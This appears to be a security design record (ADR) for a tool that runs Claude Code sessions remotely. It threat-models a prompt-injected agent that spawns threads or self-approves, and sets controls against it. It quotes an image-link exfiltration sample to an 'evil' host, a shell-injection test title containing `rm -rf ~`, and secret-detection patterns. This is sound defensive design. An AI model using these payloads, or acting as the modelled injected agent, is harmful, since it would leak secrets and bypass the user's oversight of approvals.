# ADR 0002 — Security: threat model and controls

- **Status:** Proposed
- **Date:** 2026-12-13
- **Scope:** daemon (`apps/daemon`), hooks (`packages/hooks`), MCP (`packages/mcp`), desktop (`apps/desktop`), iOS (`apps/ios`)
- **Relates to:** SPEC §0.9 (security principle), §4.2 (hooks), §4.5 (MCP), §4.7 (API), §6 (iOS), §10 (fixtures), ADR 0001 (M0 PoC)

> TL;DR: Loopback + Tailscale IPv4 only. Two kinds of credential: a **local token** (file, 0600, used only on loopback)
> and per-device **device tokens** (paired by QR code, bound to one Tailscale node, the only credential that can approve
> permissions). Every approval is one-shot, bound to a permission id + thread id + input digest, expires, and is audit-logged.
> MCP spawns are capped and rate-limited, and spawned threads are never auto-approved. The §8 checklist is the part
> M2/M3/M5/M6 implementers must follow.

---

## 1. Context

ccx is a personal tool: one human, one Mac (daemon, tmux, `claude`), one or more of their own iPhones, connected over
Tailscale. Anyone who can send a prompt into a `claude` TUI, or answer one of its permission prompts, can **run code as the
user**. So the ccx API is effectively a remote shell, and we design it like one.

## 2. Assets

| # | Asset | Why it matters |
|---|---|---|
| A1 | Code, worktrees, git credentials on the Mac | Theft or tampering; `git push` with the user's credentials |
| A2 | Claude sessions and transcripts (`~/.claude/projects/**.jsonl`, exports) | Contain code, secrets that were printed, and private prompts |
| A3 | **Sending prompts / approving permissions** | ≈ remote code execution as the user (`!cmd` bash mode, tool approvals) |
| A4 | Local token (`$CCX_HOME/token`) and device tokens | Grant A3 |
| A5 | APNs auth key (`.p8`) | Can push to every app on the Apple team, so it can send fake approval prompts |
| A6 | SSH access to the Mac (iOS terminal) | Interactive shell / `tmux attach` |
| A7 | ccx organization state (SQLite, `$CCX_HOME`) | Integrity matters (principle 8); tampering could redirect `--resume` |

## 3. Actors and trust

| Actor | Trust | Can reach | Main threats |
|---|---|---|---|
| The user (human) at Mac or iPhone | Trusted | Everything | — |
| Same-uid processes on the Mac (incl. `claude` and its tools) | **Partially trusted.** The same uid can read the token and run `tmux send-keys`. | Loopback, files | See "prompt-injected Claude" |
| Other local users / other-uid processes on the Mac | Untrusted | `127.0.0.1` ports, `ps` output (macOS shows other users' argv) | Spoofed hooks, token sniffing via argv, squatting the loopback port |
| Own other tailnet devices (laptop, iPad) | Untrusted unless paired | Tailscale IP, subject to ACL | Using a stolen token; lateral movement from a compromised device |
| Tailnet peers that are not the user (shared tailnet, shared-in nodes, a node shared out to a friend) | Untrusted | Tailscale IP unless ACL blocks | Brute force, replay, approving permissions |
| Internet | Untrusted | **Nothing** (no 0.0.0.0, no Funnel) | — |
| **Prompt-injected Claude** (malicious web page, issue, or tool result steering a ccx-managed `claude`) | Untrusted intent, user's uid | ccx MCP tools, any shell commands the user has allowed | Fork bombs, spawning threads with malicious prompts in other projects, self-approval, reading other projects |
| **Malicious repo content** (files, README, `.claude/`, `.mcp.json`, transcripts that quote them) | Untrusted data | Rendered in desktop/iOS views; reaches Claude | XSS in the Tauri webview (→ IPC → RCE), exfiltration through rendered remote images, terminal escape injection, argv/shell injection through titles/branches |
| Apple (APNs), Tailscale coordination server | Trusted infrastructure, but minimize what they see | Push payloads / node keys | Metadata exposure |

**Explicit non-goal (residual risk R1):** ccx cannot defend against a same-uid process that already has unsupervised
shell access. If `claude` can run arbitrary Bash without a prompt, it can read the local token or type into another
tmux window. The real boundary there is Claude Code's own permission system. ccx's job is to **not weaken it**:
no ccx path auto-approves anything, and the credential that can approve never lives where the agent can read it.

## 4. Decisions

### 4.1 Network exposure

**D1. Listeners.** The daemon binds exactly these addresses and nothing else:

| Listener | Address | Class | Purpose |
|---|---|---|---|
| L-local | `127.0.0.1:47800` (`CCX_PORT`) | `local` | hooks, statusline, MCP, CLI, desktop app, PTY bridge, pairing start |
| L-ts | `<tailscale IPv4>:47800` | `remote` | iOS (and any other paired device) |
| L-serve (optional, replaces L-ts) | `127.0.0.1:47801` | `remote` | target of `tailscale serve`, only when serve mode is on |

- Never `0.0.0.0`, `::`, `localhost` (it can resolve to `::1` and to other interfaces through misconfiguration), a LAN IP, or IPv6 Tailscale (`fd7a:115c:a1e0::/48`) in v1.
- Config validation **refuses to start** if any configured bind host is not in {`127.0.0.1`, the detected Tailscale IPv4}.
- The listener class decides which endpoints exist on it (see D9). Endpoints that are not allowed on a listener return `404` there, not `401`.

**D2. Detecting the Tailscale IP.**
- Source of truth is Tailscale itself: `tailscale ip -4` (binary path from `CCX_TAILSCALE_BIN`, default `tailscale` on `PATH`,
  falling back to `/Applications/Tailscale.app/Contents/MacOS/Tailscale`). **Never** "the first interface with a 100.x address".
  Carrier and hotspot networks also use 100.64.0.0/10 on `en0`, so guessing from interfaces could expose the daemon to a carrier LAN.
- Accept the address only if it is in `100.64.0.0/10` **and** is assigned to a `utun*` interface.
- If Tailscale is down or not logged in, run **loopback only** and report `remote: down` in `ccx doctor` and `GET /v1/state`.

**D3. Re-detection and rebinding.** Tailscale often comes up after launchd starts the daemon, and the IP can change after a re-login or a tailnet switch.
- Poll with backoff at startup (1s → 30s cap), then every 10s. Also re-detect right away after any bind error on L-ts.
- When the IP changes: open the new listener first, then close the old one, then close any WebSocket that arrived on the old address. Log the transition (IPs are not secret).
- When the IP disappears: close L-ts. L-local is never affected.

**D4. Encryption.** v1 uses plain HTTP/WS inside Tailscale. WireGuard already gives end-to-end encryption and node
authentication. Optional **`tailscale serve`** HTTPS mode (`https://<mac>.<tailnet>.ts.net`, Let's Encrypt cert):
- serve must proxy to **`http://127.0.0.1:47801`** (L-serve, class `remote`), **never** to 47800. Otherwise every tailnet request would look like it came from loopback and would reach `local`-only endpoints (hooks, PTY).
- In serve mode the daemon does not bind L-ts. It identifies the peer from `X-Forwarded-For` / `Tailscale-User-Login`, which serve sets and strips from client input.
- Use serve mode if iOS ATS rejects plain `http://100.x` (verify in M5).

**D5. No internet exposure.** No Funnel, no port forwarding, no UPnP. At startup and on every re-detection the daemon runs
`tailscale serve status --json`. If Funnel is enabled for 47800 or 47801 it **refuses to open remote listeners** and alerts (log, `ccx doctor`, desktop banner).

**D6. Tailscale ACL recommendation** (document in README; ccx does not edit the tailnet policy). Tag the Mac and
allow only the owner's devices to reach the ccx port and SSH. The `tests` block lets Tailscale verify the policy:

```jsonc
{
  "tagOwners": { "tag:ccx-host": ["autogroup:admin"], "tag:ccx-client": ["autogroup:admin"] },
  "acls": [
    { "action": "accept", "src": ["tag:ccx-client"], "dst": ["tag:ccx-host:47800,443,22"] }
    // ...your other rules; do NOT add a broad "*:*" rule that covers tag:ccx-host
  ],
  "tests": [
    { "src": "tag:ccx-client", "accept": ["tag:ccx-host:47800", "tag:ccx-host:22"] },
    { "src": "someone-else@example.com", "deny": ["tag:ccx-host:47800", "tag:ccx-host:22"] }
  ]
}
```

- Do not share the Mac node to other tailnets. If it must be shared, D11 (node binding) still blocks access.
- **D7. Defense in depth independent of the ACL:** on every new remote connection (results cached per source IP for 60s), the daemon runs
  `tailscale whois --json <src-ip>` and requires (a) `UserProfile.LoginName ∈ remote.allowedLogins` (set at first pairing) and
  (b) for authenticated requests, the node's stable ID matches the device record (D11). If whois is unavailable, remote requests **fail closed** (`503`).
  `remote.requireWhois=false` is an explicit opt-out.

**D8. Browser-origin attacks (DNS rebinding, CSWSH).**
- Host header allowlist: `127.0.0.1:<port>`, the current Tailscale IP:port, and the MagicDNS name in serve mode. Anything else gets `421`.
- Requests carrying an `Origin` header must match the allowlist (the Tauri origin and the serve origin). WebSocket upgrades are checked the same way.
- No CORS wildcard. Auth never uses cookies, so classic CSRF does not apply.

### 4.2 Credentials and authentication

**D9. Two credential classes.**

| | Local token | Device token |
|---|---|---|
| Format | `ccx_` + base64url(32 random bytes) (256-bit) | `ccxd_<deviceId>_` + base64url(32 random bytes) |
| Stored | `$CCX_HOME/token`, mode `0600`, `$CCX_HOME` mode `0700` | iOS Keychain (D12). The daemon stores only its SHA-256 in SQLite `devices` |
| Valid on | **L-local only** | **L-ts / L-serve only**, and only from the bound Tailscale node (D11) |
| Used by | hooks, statusline, MCP server, `ccx` CLI, desktop app | iOS app (+ its notification extension) |
| Can | ingest hooks/statusline, read state, thread CRUD/prompt/fork, PTY bridge, start pairing, list/revoke devices, rotate | read state, events, thread CRUD/prompt/fork, **decide permissions**, register push token, revoke itself |
| Cannot | **decide permissions**, claim a pairing | hooks, statusline, PTY, start pairing, device admin |

Rationale: the local token is readable by everything running as the user, including `claude` (R1). It must therefore
never be enough to approve a permission. On the Mac the human approves in the real TUI. Remote approval is the only
API approval path, and it needs a device token that lives in the phone's Keychain. A stolen local token is useless off the Mac.

- Generation uses the CSPRNG only (`crypto.getRandomValues` / `SecRandomCopyBytes`). The `ccx_` / `ccxd_` prefixes let secret scanners and log redaction recognize the tokens.
- The token file is written atomically: create a temp file in `$CCX_HOME` with `O_CREAT|O_EXCL`, mode `0600`, `fsync`, then `rename`. The daemon sets `umask 077` at startup.
- **The daemon refuses to start** if `$CCX_HOME` or `token` is group/world-accessible or is owned by another uid, and prints the `chmod` fix. It never auto-loosens or silently "fixes" a foreign-owned file.
- **Constant-time compare:** hash the presented secret with SHA-256 and compare with `crypto.timingSafeEqual` against the stored hash (equal lengths by construction). Device lookup uses the non-secret `deviceId` part, never a DB `WHERE token = ?`.
- Transport: `Authorization: Bearer <token>` only. **Never in URLs:** any request with a `token`, `access_token` or `auth` query parameter gets `400` (so nobody builds it by accident). **Never in argv or environment variables:** argv is visible to other users through `ps` on macOS, and the environment is inherited by `claude` and every tool it runs. Components read the token file themselves. `CCX_DAEMON_URL` and `CCX_THREAD_ID` in the env are fine.
- Auth failures on remote listeners: after 10 failures per source IP per minute, return `429` for 5 minutes. No lockout on L-local (that would let a local process DoS the hooks).

**D10. WebSocket auth.**
1. Preferred: `Authorization: Bearer` on the upgrade request. iOS (`URLSessionWebSocketTask` / `URLRequest`) and Bun/Rust clients support it. **The desktop app opens its WS from the Rust side** (Tauri plugin / `tokio-tungstenite`), so the webview never holds the token.
2. Fallback only for JS contexts that cannot set headers: `Sec-WebSocket-Protocol: ccx.v1, ccx.bearer.<token>`. The server echoes **only** `ccx.v1`, never logs the protocol header, and the fallback is accepted on L-local only.
3. Auth is checked **before** the upgrade (`401`, no socket). The daemon keeps a credential → connections map. On rotation or revocation it closes the affected sockets with code `4401`.

Rejected: `?token=` query strings (they end up in logs and history), cookies (CSRF), and a separate WS-ticket endpoint (more moving parts for little gain given D10.1).

**D11. Pairing (iOS).** This is how a device token is created.

```
Mac: `ccx pair` or Desktop "Pair iPhone"           iPhone (in-app scanner only)
 1. POST /v1/pairing (local token, L-local)
    ← { pairingId, code (128-bit), expiresAt: +120s }
 2. Show QR:  ccx-pair:v1:<base64url(JSON)>
    JSON = { v:1, host:"100.x.y.z" | "<mac>.ts.net",
             port:47800, scheme:"http"|"https",
             code, sshHostKeySha256, macName }
                                                    3. Scan → POST /v1/pair/claim on L-ts/L-serve
                                                       { code, deviceName }  (no auth header)
 4. Daemon checks: code matches (constant-time), unused, unexpired;
    source is a remote listener; source node ≠ this Mac's own node;
    whois → login + node name.
 5. Mac shows: "Pair 'iPhone 17' (node my-iphone, login u@x) from 100.a.b.c? [y/N]"
    → user confirms on the Mac (TTY / desktop dialog)
                                                    6. ← { deviceId, deviceToken } once
                                                       → stored in Keychain (D12)
 7. Device record { id, name, nodeStableId, login, tokenSha256, createdAt, lastSeenAt }
    Audit "device.paired". Existing devices get a push "New device paired".
```

- The QR payload is **not** a registered URL scheme. Only the in-app scanner reads it, so another app or the system camera cannot receive the code.
- One pairing window at a time. The code is single-use, valid for 120s, and the window closes after 5 failed claims. `POST /v1/pair/claim` returns `404` when no window is open.
- The confirmation in step 5 plus "source ≠ own node" blocks a same-uid agent (R1) from running `ccx pair` and claiming the code from the Mac itself.
  `pairing.allowLoopbackClaim` (default `false`) exists only for simulator and tests.
- First pairing sets `remote.allowedLogins = [login]`.
- `sshHostKeySha256` in the QR is how iOS pins the SSH host key (D19) with no trust-on-first-use step.
- Revoke: `ccx devices revoke <id|--all>`, or "Forget this Mac" in iOS (`DELETE /v1/devices/self` + Keychain delete). Revoking also deletes the device's push token and closes its sockets.

**D12. Client-side storage.**
- **iOS:** Keychain `kSecClassGenericPassword`, `kSecAttrAccessibleAfterFirstUnlockThisDeviceOnly` (so background reconnect and the
  notification extension work after first unlock), `kSecAttrSynchronizable = false`, shared through a Keychain access group with the notification
  service extension only. Never in `UserDefaults`, files, or logs. Because of "ThisDeviceOnly", the token never goes into iCloud or device backups.
- **Desktop:** the Rust side reads `$CCX_HOME/token` when needed, keeps it in memory only, and re-reads it after a `401` (rotation). It is never written to
  localStorage, IndexedDB, or Tauri store. The webview never sees it (D10.1). In v1 the macOS Keychain is not used: the file is canonical, and the desktop has no approve scope.
  If a desktop approve UI is ever added, it must pair as a device and keep that token in the Keychain with an app-only ACL.

**D13. Rotation.** `ccx token rotate`:
- If the daemon is running: `POST /v1/admin/rotate-token` (local token, L-local). The daemon generates a new token, writes it atomically (D9), swaps it in memory, closes the old token's sockets (`4401`), and writes the audit entry `token.rotated`.
- If the daemon is down: the CLI writes the file through the same library function.
- Hooks, MCP and CLI read the file on every invocation, so they pick up the new token automatically. The desktop re-reads after `401`.
- Device tokens are not rotated in place: revoke the device and pair again.

### 4.3 Hook and statusline endpoints

**D14. Ingestion.** `POST /v1/hooks/:event` and `POST /v1/statusline`:
- L-local only, local token only. A spoofed event from another local user fails with `401` (no token). A same-uid spoof is R1.
- `:event` must be in an allowlist (`SessionStart`, `UserPromptSubmit`, `Notification`, `Stop`, `PreToolUse`, `PostToolUse`, `SubagentStop`, `PermissionRequest` — final names come from ADR 0001). Unknown events get `404`.
- Body cap 2 MiB (`413`; the hook still exits 0). JSON must parse, and the daemon only reads fields it knows.
- Thread binding: the hook sends `CCX_THREAD_ID` from its env. Once a `session_id` is bound to a thread (on `SessionStart`), events that claim a different thread for that session are rejected and audited. Events with no thread id are accepted as "unmanaged" (principle 4).
- **Hook scripts:** read the token from the file. Send it without putting it in argv: use `fetch` in Bun, or `curl --config -` / `-H @-` fed through stdin. Set a 2s connect timeout. On any error, exit 0 with no output. They never echo the token or the payload to stderr (Claude Code may show hook stderr).
- Port squatting (another uid binds 127.0.0.1:47800 first and collects tokens from hooks): on `EADDRINUSE` the daemon **exits non-zero** and `ccx doctor` names the process that owns the port. Hooks only connect to the port in `$CCX_HOME/daemon.json`, which the daemon writes with mode 0600. **Follow-up (M2.x, should):** move hooks, statusline, MCP and CLI to a Unix socket `$CCX_HOME/run/daemon.sock` (directory mode 0700). That removes squatting and the cross-uid loopback surface completely.

**D15. Permission decisions** (the core of M6).
- On `PermissionRequest`, the daemon creates a record `{ id: 128-bit random, threadId, sessionId, toolUseId?, toolName, inputDigest: sha256(canonical JSON of tool_input), summary, createdAt, expiresAt: +120s, state: pending }` and **holds the hook's HTTP request open**. `ccx install` sets that hook's `timeout` to 130s.
- `POST /v1/permissions/:id` body `{ threadId, inputDigest, decision: "allow"|"deny" }`:
  - **Device token only** (D9). A local token gets `403`, even on loopback.
  - `threadId` and `inputDigest` must match the record (`409` otherwise). The digest proves the phone approved exactly the command it displayed.
  - **One-shot**, as an atomic compare-and-swap in SQLite: `UPDATE ... SET state='decided' WHERE id=? AND state='pending' AND expires_at > now()`. Zero rows means `409` if already decided and `410` if expired or cancelled.
  - The decision goes back to Claude Code **only** through the hook connection that is still open. If that connection closed (for example the user answered in the TUI, or Claude Code killed the hook), the record becomes `cancelled` and nothing is sent.
- **Fail safe:** timeout, daemon error, daemon down, or a malformed response all mean the hook outputs **no decision**, so Claude Code falls back to the normal TUI prompt. No code path turns an error into `allow`. "Always allow"-style persistent rules are **never** written by ccx. Decisions are per request only.
- The daemon never decides on its own: there is no auto-approve, no allowlist in ccx, and no "approve all".

**D16. Audit log.** `$CCX_HOME/audit.jsonl`, mode 0600, opened `O_APPEND`, rotated at 10 MiB, keeps 5 files. `ccx audit tail` reads it. One JSON object per line:
`{ ts, kind, actor: {credential: "local"|"device:<id>", listener, srcIp, node?}, threadId?, ... }`

| kind | Extra fields |
|---|---|
| `permission.requested` / `.decided` / `.expired` / `.cancelled` | permissionId, toolName, inputDigest, summary (≤200 chars), decision, latencyMs |
| `device.paired` / `.revoked`, `pairing.started` / `.failed` | deviceId, name, login, node |
| `token.rotated` | — |
| `mcp.spawn_thread` / `.spawn_fork` / `.rename` / `.denied` | parentThreadId, newThreadId, project, **full prompt**, reason for denial |
| `prompt.sent` | origin (`device`/`cli`/`desktop`/`mcp`), length, sha256 |
| `auth.failed` | aggregated per (srcIp, listener, minute); **never** the presented token |

**Never written anywhere:** tokens, pairing codes, the APNs JWT/key, or `Authorization` / `Sec-WebSocket-Protocol` headers. All loggers pass through a
redactor for `ccx_[A-Za-z0-9_-]{43}`, `ccxd_\S+`, `Bearer \S+`. Request bodies are not logged at `info`.

### 4.4 MCP tool abuse (prompt-injected Claude)

ccx MCP tools are likely to be auto-allowed in user settings, which makes them the cheapest path for injected
instructions to fan out. Caps are enforced **in the daemon's thread service** (so a direct API call made with the local
token gets the same global caps) and stricter on `/v1/mcp/*`.

**D17. MCP controls.**

| Control | Default |
|---|---|
| Global cap on live threads (not done/failed), any origin | 20 |
| Global cap on concurrently running `claude` processes started by ccx | 8 (any extra are created idle and lazy, as in SPEC §4.6) |
| Live MCP-spawned children per parent thread | 4 |
| Max fork/spawn depth through MCP ancestry | 3 |
| MCP spawn rate | 1 per 20s per parent; 10 per hour globally |
| `spawn_thread(project)` target | **Same project only.** Cross-project only if the target project has `allowMcpSpawnFrom` containing the caller's project id or `"*"`. Project must already be registered (by id or exact name). Never a raw path. MCP can never add projects. |
| `list_threads` scope | Caller's project plus projects that allow spawns from it |
| Prompt via MCP | ≤ 8 KiB. **Rejected** if, after trimming, it starts with `!` (bash mode), `/` (slash command, e.g. `/permissions`) or `#`. Logged in full (D16) and tagged in the UI as "from Claude (thread X)". |
| `rename_thread` / `set_status_note` | ≤ 80 / ≤ 140 chars; rate 10/min |

- **Spawned threads are never auto-approved** and are started exactly like user threads. Never `--dangerously-skip-permissions`, `--permission-mode bypassPermissions|acceptEdits`, or extra `--allowedTools`. They are marked `origin: "mcp", spawnedBy` and shown with a badge. Their permission prompts on iOS show "spawned by <parent>".
- The daemon **never** auto-accepts Claude Code's folder-trust dialog or `.mcp.json` approval prompts, and never writes trust flags into `~/.claude.json`.
- Caps answer with an MCP tool error that Claude can read ("cap reached: …"), plus an `mcp.denied` audit entry.
- **Text sanitizing (all origins):** strip C0/C1 control characters except `\n`/`\t`, `ESC`, and Unicode bidi overrides (U+202A–202E, U+2066–2069) from prompts, titles and notes. Inject prompts with `tmux send-keys -l` (literal) or as a bracketed paste (`load-buffer` + `paste-buffer -p`), never as key names. Device-origin prompts **may** start with `/` or `!`: the human sent them.
- **No shell interpolation anywhere:** tmux and git are spawned with argv arrays. Branch names come from titles reduced to `[a-z0-9-]`, prefixed `ccx/`, max 60 chars. Worktree paths are resolved and must lie under the configured worktree root.

### 4.5 Rendering untrusted content (malicious repo / transcripts)

**D18.** Transcripts, tool results, titles and notes are untrusted.
- **Desktop (Tauri):** strict CSP `default-src 'self'; connect-src 'self' http://127.0.0.1:47800 ws://127.0.0.1:47800; img-src 'self' data:; script-src 'self'`. No `dangerouslySetInnerHTML`. Markdown is rendered with raw HTML disabled. Tauri capabilities are minimal: no `shell`, `fs`, or arbitrary `opener`. Links open only on click, through an allowlisted `http(s)` opener that shows the full URL.
- **iOS:** use `AttributedString(markdown:)` or an equivalent that does not run HTML or JavaScript. No `WKWebView` for transcripts. Links need a tap and show their host.
- **Remote images in transcripts are never auto-loaded on either client.** `![](https://evil/?q=<secret>)` is an exfiltration channel.
- The xterm.js PTY bridge is L-local only. It passes raw bytes, which is acceptable because it attaches to the real TUI (same trust as a Terminal.app window).

### 4.6 iOS terminal over SSH

**D19. SSH.**
- **Keys only.** There is no password field anywhere in the app and no password storage.
- Key: P-256 in the Secure Enclave if the chosen Swift SSH library can sign through `SecKey`. Otherwise Ed25519 in the Keychain with
  `WhenUnlockedThisDeviceOnly`. Generated on the device, never exported, and the app shows the public key for copying.
- Recommended `authorized_keys` line (shown by the app, documented by `ccx`). With it, a stolen phone key can only attach to ccx tmux windows and only from the tailnet:
  ```
  from="100.64.0.0/10",restrict,pty,command="/usr/local/bin/ccx ssh-attach" ecdsa-sha2-nistp256 AAAA... ccx-iphone
  ```
  `ccx ssh-attach` validates `SSH_ORIGINAL_COMMAND` against `^attach [A-Za-z0-9_-]{1,64}$` and `exec`s `tmux attach -t ccx:<id>`.
- **Host key pinning:** the SHA-256 fingerprint arrives in the pairing QR (D11). On a mismatch the connection fails hard, with no "connect anyway" option. Re-pair to update it.
- Server options: (1) macOS Remote Login (the user's own `sshd`). Recommend `PasswordAuthentication no` and `KbdInteractiveAuthentication no`, and note that Remote Login listens on all interfaces, so restrict port 22 through the ACL or the macOS firewall. (2) **Tailscale SSH** as an option: no `sshd` exposure, and auth comes from the tailnet identity plus the `ssh` ACL rules. It is only available with the open-source `tailscaled` variant on macOS, not the App Store app.
- The daemon never manages `sshd_config` or `authorized_keys`. It only prints recommendations.

### 4.7 Push (APNs)

**D20.**
- The APNs `.p8` key lives at `$CCX_HOME/apns/AuthKey_<id>.p8` with mode 0600 (path configurable via `CCX_APNS_KEY`). It is never in the repo (recommend `*.p8` in `.gitignore`), and the JWT is never logged.
- **The payload carries only IDs:** `{ permissionId, threadId }` plus a generic alert ("Permission needed"). A **Notification Service Extension** fetches tool, summary and digest from the daemon over Tailscale using the device token. Apple never sees command text, and a forged push (for example from a leaked `.p8`) cannot show misleading content.
- Notification actions: **Allow** appears only if the extension fetched the details successfully. Otherwise only **Review** (opens the app) and **Deny** appear. Allow and Deny use `UNNotificationActionOptions.authenticationRequired`, so they cannot be used from the lock screen without Face ID or passcode.
- If the key leaks, revoke it in the Apple Developer portal and put a new key in place. The device tokens are unaffected.

### 4.8 Transcripts, exports, fixtures

**D21. Exports** (`Stop` hook → SPEC §4.2 `.ccx/exports/<thread>/<ts>.md`, relative to the thread's worktree):
- Before the first write, the daemon runs `git check-ignore -q .ccx/exports/probe`. If the path is not ignored, it appends `/.ccx/` to the repo's **`$(git rev-parse --git-common-dir)/info/exclude`**, which is local and never committed, then checks again. If it is still not ignored, it writes to `$CCX_HOME/exports/<projectId>/<threadId>/` instead.
- Directories are 0700 and files 0600. Exports are deleted together with the worktree when a thread is deleted.
- Guidance for users: also add `.ccx/` to the global gitignore (`core.excludesFile`).

**D22. Fixtures (SPEC §10).** Never commit real transcripts. Every file under `fixtures/` is redacted with these rules:
- home paths → `/Users/user`; usernames, emails, hostnames → placeholders
- Tailscale IPs → `100.64.0.x`
- session and message UUIDs → regenerated, keeping references consistent
- secrets matching `ccx_`, `ccxd_`, `sk-ant-`, `ghp_`, `github_pat_`, `AKIA`, or `-----BEGIN` → `<redacted>`
- repo content → synthetic

CI runs `gitleaks` on the repo, plus a fixture linter that fails on `/Users/(?!user\b)`, `100\.(?!64\.0\.)` addresses, and the secret patterns above.

### 4.9 Supply chain

**D23.**
- Commit all lockfiles (`bun.lock`, `Cargo.lock`, `Package.resolved`). CI uses `bun install --frozen-lockfile`, `cargo build --locked`, and resolved SwiftPM.
- Pin runtime dependencies to exact versions (no `^`/`~`). Keep `trustedDependencies` empty: dependency lifecycle scripts do not run unless they are justified in a PR.
- Minimize dependencies in the daemon, hooks and MCP: prefer Bun built-ins (`Bun.serve`, `bun:sqlite`, `crypto`). A new runtime dependency in these packages needs a one-line justification in the PR description.
- GitHub Actions: pin by commit SHA, default to `permissions: contents: read`, give PR builds no secrets, and never use `pull_request_target`.
- CI gates: typecheck, tests, lint, codegen up to date (SPEC §10), `gitleaks`, the fixture linter, and `osv-scanner` on the lockfiles (weekly + every PR).
- Renovate or Dependabot PRs are reviewed like any other PR. No automerge.
- No Tauri auto-updater in v1 (local builds). The launchd plist is in `~/Library/LaunchAgents`, mode 0644, and points to an absolute daemon path that other users cannot write.

## 5. Consequences

- **Good:** a stolen local token is worthless off the Mac and cannot approve anything. A stolen phone token is worthless from any other node. Every approval can be traced to a device. MCP fan-out is bounded.
- **Cost:** pairing needs a confirmation on the Mac. The remote listener depends on the `tailscale` CLI being reachable (or needs an explicit opt-out). The desktop app cannot approve permissions in v1 (it doesn't need to: the TUI is right there).
- **Residual risks:**
  - **R1:** same-uid code with unsupervised shell. Mitigation: `ccx install` adds best-effort `permissions.deny` rules `Read($CCX_HOME/**)` and `Edit($CCX_HOME/**)`, and recommends an `ask` rule for `Bash(tmux send-keys:*)`.
  - **R2:** we trust the Tailscale coordination server and Apple.
  - **R3:** someone with the phone unlocked can approve permissions.
  - **R4:** squatting the loopback TCP port, until the Unix socket lands (D14).

## 6. Alternatives considered (rejected)

- **One shared token everywhere:** no per-device revocation, and the agent could read the token that approves things.
- **mTLS / custom CA:** heavy certificate management on iOS. WireGuard already authenticates the nodes.
- **Tailscale identity only, no token:** local processes and shared nodes would get in. Rejected as the *sole* control, but kept as a second factor (D7, D11).
- **Embedding `tsnet` so the daemon is its own tailnet node:** would isolate the daemon nicely, but it is Go and the daemon is Bun. Revisit later.
- **Binding `0.0.0.0` with a firewall:** violates SPEC §0.9.

## 7. Open questions (verify in M0 / M5)

1. Exact `PermissionRequest` hook name, payload, decision output format, and what happens to a running hook when the user answers in the TUI (ADR 0001). Affects the "cancelled" handling in D15.
2. Does `--fork-session` carry session-scoped "allow for this session" grants into the fork? If yes, D17 must say how MCP-spawned forks avoid inheriting them.
3. Does a bracketed paste that starts with `!` switch the TUI into bash mode? D17 rejects such MCP prompts either way. This answer decides whether device prompts need a warning.
4. Does iOS ATS (`NSAllowsLocalNetworking`) allow plain `http://100.x`? If not, serve mode (D4) becomes the default on iOS.

## 8. Implementation checklist

Owner milestone in brackets. "Test" names the test that must exist and pass in CI (paths are suggestions). Daemon tests run
with a temp `CCX_HOME` and a **fake `tailscale` binary** (`CCX_TAILSCALE_BIN`) that prints scripted `ip -4`, `whois --json` and
`serve status --json` output. Tests never touch the real `~/.ccx`, `~/.claude*`, or launchd.

| # | Control | Where enforced | Test that proves it |
|---|---|---|---|
| C1 [M2] | Binds only 127.0.0.1 + Tailscale IPv4; config with `0.0.0.0`, `::`, `localhost`, or a LAN IP refuses to start | `daemon/src/net/listeners.ts`, config validation | `listeners.test.ts`: fake TS IP → bound addrs == {127.0.0.1, 100.64.0.5}; each forbidden host → startup throws |
| C2 [M2] | TS IP comes only from the tailscale CLI, must be in 100.64/10 and on a `utun` interface | `net/tailscale.ts` | fake CLI returns `192.168.1.5` or 100.x not on utun → no remote listener |
| C3 [M2] | Late Tailscale / IP change → rebind; TS down → loopback only | `net/listeners.ts` poller | fake CLI: none → 100.64.0.5 → 100.64.0.9 → none; check bound addrs at each step, old addr connection closed |
| C4 [M2] | Funnel on 47800/47801 → no remote listener | `net/tailscale.ts` | fake `serve status` with AllowFunnel → remote down, alert emitted |
| C5 [M2] | Endpoint ↔ listener class matrix (hooks, statusline, PTY, pairing start, admin = local only; pair/claim = remote only) | `http/router.ts` route table | table-driven test over every route × listener → 404 where disallowed |
| C6 [M2] | Host and Origin allowlists (DNS rebinding, CSWSH) | `http/middleware/host.ts` | `Host: evil.com` → 421; WS upgrade with `Origin: https://evil.com` → 403 |
| C7 [M2] | Token is 256-bit CSPRNG, `ccx_` prefix, atomic 0600 write; `$CCX_HOME` 0700 | `auth/token.ts` | stat modes; length/charset; concurrent writes leave exactly one valid file |
| C8 [M2] | Refuse to start on loose perms or foreign owner | `auth/token.ts` startup check | chmod 0644 → startup error with fix hint; file unchanged |
| C9 [M2] | Constant-time hashed compare; device lookup by id | `auth/verify.ts` | unit test; lint rule or grep test: no `===` on token values |
| C10 [M2] | Credential scope matrix (D9): local on L-local only; device on remote only; local token cannot decide permissions | `auth/scopes.ts` | table-driven: credential × listener × route → expected status (incl. local → `POST /v1/permissions/:id` = 403) |
| C11 [M2] | No tokens in URLs | `http/middleware/no-query-secrets.ts` | `?token=x` → 400 |
| C12 [M2] | WS auth before upgrade; subprotocol fallback only on L-local; server echoes only `ccx.v1` | `ws/upgrade.ts` | no auth → 401 and no socket; fallback on remote → 401; response protocol header == `ccx.v1` |
| C13 [M2] | Rotate/revoke closes affected sockets with 4401 | `auth/sessions.ts` | open WS, rotate → close code 4401; new token works, old → 401 |
| C14 [M2] | Remote auth-failure rate limit; none on loopback | `http/middleware/ratelimit.ts` | 11 bad attempts from a remote IP → 429; 100 bad attempts on loopback → still 401 |
| C15 [M2] | Remote whois login allowlist + node binding; fail closed | `net/whois.ts` | fake whois with other login → 403; whois error → 503; device token from a different node → 401 |
| C16 [M2] | Canary: token never in logs, audit, stderr, argv | logger redactor; hook scripts | run whole suite with a known canary token, grep all captured logs and audit → 0 hits; hook test with a `curl` shim records argv/env → no token |
| C17 [M2] | Hook ingest: event allowlist, 2 MiB cap, session↔thread binding | `routes/hooks.ts` | unknown event → 404; 3 MiB → 413; session bound to T1 posting as T2 → rejected + audited |
| C18 [M2] | Hooks fail open (exit 0, no output) when the daemon is down, slow, or returns 401 | `packages/hooks` | run hook with closed port / 5s-sleep server / 401 → exit 0 within 2.5s, empty stdout |
| C19 [M2] | EADDRINUSE → daemon exits non-zero | `net/listeners.ts` | occupy port first → exit code ≠ 0, message names the port |
| C20 [M2] | Exports are git-ignored via `info/exclude`, with fallback to `$CCX_HOME` | `exports/writer.ts` | temp repo without ignore → exclude added, `git status --porcelain` clean; read-only exclude → fallback path |
| C21 [M2] | argv-only spawning; branch/path sanitizing | `tmux/*.ts`, `git/*.ts` | title `"; rm -rf ~ $(x)` → branch `ccx/rm-rf-x`; worktree path stays under root; grep test: no `shell: true` / `sh -c` |
